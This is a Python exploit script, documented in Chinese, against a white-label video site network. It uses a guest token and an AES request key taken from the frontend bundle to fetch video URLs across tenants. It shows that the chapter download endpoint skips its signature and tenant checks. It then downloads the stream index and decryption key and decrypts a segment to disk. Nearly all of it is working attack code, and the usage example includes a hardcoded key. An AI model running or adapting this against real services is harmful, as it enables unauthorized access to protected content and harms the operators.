#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
白标 H5 站群章节媒体下载签名绕过（access / s / a 全不校验）
  症结：GET /d/v2/chapter/dl/txt 本应校验 access 签名并按 s/a 绑定租户，
        实测三者全不校验 —— 只要知道 /admin/txt/<hash>/index.txt 里的 hash
        就能匿名下载 index、AES key 与全部分片。
  hash 来源：POST /p/api/v1/adult/video/detail 或 /p/api/v1/video/details
        （免费游客 JWT 即可，响应直接给完整下载 URL）。

前置：x-yes-2 协议 + AES-128-ECB 请求体（key 硬编码在前端 bundle，换站需重取）
      body = base64(AES-128-ECB(JSON, PKCS#7))，JSON 必含 siteId/deviceId/毫秒 time
      令牌放 sessionId 头；H5 UA + Referer

用法：
  python3 chapter_dl_sigbypass.py --base https://<api域> \
      --own-site 420022 --target-site 90018 --vid 322 --key 'RZM15kr$Oh=IxG#o'

依赖：pip install pycryptodome requests
"""
import argparse
import base64
import hashlib
import json
import re
import secrets
import sys
import time

import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad

BLOCK = 16
UA = ("Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 "
      "(KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1")


class Crypter:
    def __init__(self, key: str):
        self.k = key.encode()[:16]

    def enc(self, obj) -> str:
        raw = json.dumps(obj, separators=(",", ":")).encode()
        return base64.b64encode(AES.new(self.k, AES.MODE_ECB).encrypt(pad(raw, BLOCK))).decode()

    def dec(self, b64: str):
        raw = unpad(AES.new(self.k, AES.MODE_ECB).decrypt(base64.b64decode(b64)), BLOCK)
        return json.loads(raw.decode())


def maybe_dec(c, v):
    if isinstance(v, str) and v and len(v) % 4 == 0:
        try:
            return c.dec(v)
        except Exception:
            return v
    return v


def session(base):
    s = requests.Session()
    s.trust_env = False
    s.headers.update({
        "User-Agent": UA,
        "Content-Type": "application/x-yes-2",
        "platform": "web h5",
        "Referer": base.rstrip("/") + "/",
        "Origin": base.rstrip("/"),
    })
    return s


def base_body(c, site_id, device_id, **kw):
    d = {"siteId": site_id, "deviceId": device_id, "time": int(time.time() * 1000)}
    d.update(kw)
    return c.enc(d)


def guest_login(s, c, base, site_id, device_id):
    r = s.post(base.rstrip("/") + "/api/v2/auth/login/guest",
               data=base_body(c, site_id, device_id, official_type=1), timeout=20)
    j = r.json()
    data = maybe_dec(c, j.get("data"))
    sid = data.get("sessionId") if isinstance(data, dict) else None
    if not sid:
        sys.exit(f"[!] 未拿到 sessionId: HTTP {r.status_code} {r.text[:200]}")
    return sid


def video_detail(s, c, base, site_id, device_id, vid, sid):
    last = None
    for path in ("/p/api/v1/adult/video/detail", "/p/api/v1/video/details"):
        r = s.post(base.rstrip("/") + path,
                   data=base_body(c, site_id, device_id, id=str(vid)),
                   headers={"sessionId": sid}, timeout=20)
        try:
            j = r.json()
        except Exception:
            continue
        data = maybe_dec(c, j.get("data"))
        if isinstance(data, dict) and data.get("url"):
            print(f"[detail] {path} => {data['url']}")
            return data["url"]
        last = (r.status_code, r.text[:200])
    sys.exit(f"[!] detail 未返回 url（末次 {last}）")


def split_url(u):
    """返回 (scheme+host, id 参数原值, s, a, access)"""
    m = re.match(r"(https?://[^/]+)(\S*)", u)
    host, rest = m.group(1), m.group(2)
    q = rest.split("?", 1)[1] if "?" in rest else ""
    from urllib.parse import parse_qs
    p = parse_qs(q, keep_blank_values=True)
    return host, p.get("id", [""])[0], p.get("s", [""])[0], p.get("a", [""])[0], p.get("access", [""])[0]


def build(host, path, cid, s, a, access):
    from urllib.parse import quote
    q = [f"id={quote(cid, safe='')}"]
    if access is not None:
        q.append(f"access={quote(access, safe='')}")
    if s is not None:
        q.append(f"s={s}")
    if a is not None:
        q.append(f"a={a}")
    return f"{host}{path}?" + "&".join(q)


def probe(sess, url, label):
    r = sess.get(url, timeout=30)
    h = hashlib.md5(r.content).hexdigest()[:12]
    print(f"[{label}] HTTP {r.status_code} {len(r.content)}B md5={h} head={r.content[:24]!r}")
    return r


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--own-site", type=int, required=True)
    ap.add_argument("--target-site", type=int, required=True)
    ap.add_argument("--vid", required=True)
    ap.add_argument("--key", required=True, help="前端 bundle 里的 AES-128-ECB 密钥")
    ap.add_argument("--device-id", default=secrets.token_hex(16))
    ap.add_argument("--out", default=".")
    a = ap.parse_args()

    c = Crypter(a.key)
    s = session(a.base)
    sid = guest_login(s, c, a.base, a.own_site, a.device_id)
    url = video_detail(s, c, a.base, a.target_site, a.device_id, a.vid, sid)

    host, cid, os_, oa, oacc = split_url(url)
    print(f"[parsed] host={host} id={cid} s={os_} a={oa} access={oacc[:16]}...")
    m = re.search(r"/d/v2/chapter/dl/txt(\?|$)", url)
    path = "/d/v2/chapter/dl/txt" if m else url.split(host, 1)[1].split("?", 1)[0]

    print("\n=== 签名矩阵（全部无 Cookie/Referer）===")
    r0 = probe(s, build(host, path, cid, os_, oa, oacc), "baseline-with-access")
    r1 = probe(s, build(host, path, cid, os_, oa, None), "no-access")
    probe(s, build(host, path, cid, os_, "0", None), "a=0")
    probe(s, build(host, path, cid, os_, "1", None), "a=1")
    probe(s, build(host, path, cid, "420022", oa, None), "s=420022")
    probe(s, build(host, path, cid, "999999", oa, None), "s=999999")
    if r1.status_code != 200 or not r1.content.startswith(b"\x00" * 0):
        pass
    ok = r0.status_code == 200 and r1.status_code == 200
    print(f"[+] 结论(签名不校验): {ok}  (基线 {r0.status_code}/{len(r0.content)} vs 无access {r1.status_code}/{len(r1.content)})")

    # index.txt = 前 16 字节 IV + m3u8 文本
    iv, text = r1.content[:16], r1.content[16:].decode("utf-8", "replace")
    if "#EXT-X-KEY" not in text:
        sys.exit("[!] 正文不是 m3u8，后续下载中止")
    key_uri = re.search(r'#EXT-X-KEY:.*?URI="([^"]+)"', text)
    key_url = key_uri.group(1) if key_uri else None
    if key_url and key_url.startswith("/"):
        key_url = host + key_url
    kbytes = s.get(key_url, timeout=30).content if key_url else b""
    print(f"[key] HTTP 200? {len(kbytes)}B")

    segs = [u if u.startswith("http") else host + "/" + u.lstrip("/")
            for u in re.findall(r"^(?!#)(\S+)$", text, re.M) if ".ts" in u]
    if not segs:
        sys.exit("[!] index 内无分片")
    seg = s.get(segs[0], timeout=60).content
    print(f"[seg] {segs[0]} => {len(seg)}B")
    plain = AES.new(kbytes, AES.MODE_CBC, iv).decrypt(seg)
    plain = plain[: len(plain) - plain[-1]]
    n = len(plain) // 188
    sync = sum(1 for i in range(n) if plain[i * 188] == 0x47)
    print(f"[decrypt] {len(plain)}B packets={n} sync={sync} ratio={sync / max(n, 1):.3f}")
    with open(f"{a.out}/chapter_{a.vid}.ts", "wb") as f:
        f.write(plain)
    print("[done] 输出 chapter_%s.ts" % a.vid)


if __name__ == "__main__":
    main()